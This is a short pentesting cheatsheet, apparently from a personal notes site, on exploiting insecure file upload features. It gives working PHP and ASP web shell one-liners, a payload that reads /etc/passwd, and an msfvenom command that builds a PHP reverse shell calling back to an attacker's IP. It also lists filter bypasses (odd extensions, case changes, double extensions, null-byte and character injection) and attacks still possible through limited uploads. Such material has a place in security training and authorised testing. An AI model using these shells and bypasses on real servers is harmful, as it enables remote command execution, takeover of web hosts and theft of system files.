---
title: 'File Upload Bypass Cheatsheet'
description: 'Web shells and extension/content-type bypass techniques for insecure upload functionality'
category: 'Web'
pubDate: '2026-12-29'
---

## Web Shells

| Payload | Description |
|---|---|
| `<?php echo file_get_contents('/etc/passwd'); ?>` | Basic PHP file read |
| `<?php system('hostname'); ?>` | Basic PHP command execution |
| `<?php system($_REQUEST['cmd']); ?>` | Basic PHP web shell |
| `<% eval request('cmd') %>` | Basic ASP web shell |
| `msfvenom -p php/reverse_php LHOST=OUR_IP LPORT=OUR_PORT -f raw > reverse.php` | Generate a PHP reverse shell |
| [PHP Web Shell](https://github.com/Arrexel/phpbash) | Interactive PHP web shell |
| [PHP Reverse Shell](https://github.com/pentestmonkey/php-reverse-shell) | Classic pentestmonkey PHP reverse shell |
| [Web/Reverse Shells](https://github.com/danielmiessler/SecLists/tree/master/Web-Shells) | List of web shells and reverse shells |

## Bypasses

| Command | Description |
|---|---|
| **Client-Side Bypass** | |
| `[CTRL+SHIFT+C]` | Toggle the page inspector to remove client-side extension checks |
| **Blacklist Bypass** | |
| `shell.phtml` | Uncommon extension |
| `shell.pHp` | Case manipulation |
| [PHP Extensions](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Upload%20Insecure%20Files/Extension%20PHP/extensions.lst) | List of alternate PHP extensions |
| [ASP Extensions](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files/Extension%20ASP) | List of alternate ASP extensions |
| [Web Extensions](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-extensions.txt) | List of web extensions |
| **Whitelist Bypass** | |
| `shell.jpg.php` | Double extension |
| `shell.php.jpg` | Reverse double extension |
| `%20`, `%0a`, `%00`, `%0d0a`, `/`, `.\`, `.`, `…` | Character injection before/after the extension |
| **Content-Type Bypass** | |
| [Content-Types](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-all-content-types.txt) | List of all content types |
| [File Signatures](https://en.wikipedia.org/wiki/List_of_file_signatures) | List of file signatures / magic bytes |

## Limited Uploads — Still Exploitable

| Potential Attack | File Types |
|---|---|
| `XSS` | HTML, JS, SVG, GIF |
| `XXE` / `SSRF` | XML, SVG, PDF, PPT, DOC |
| `DoS` | ZIP, JPG, PNG |
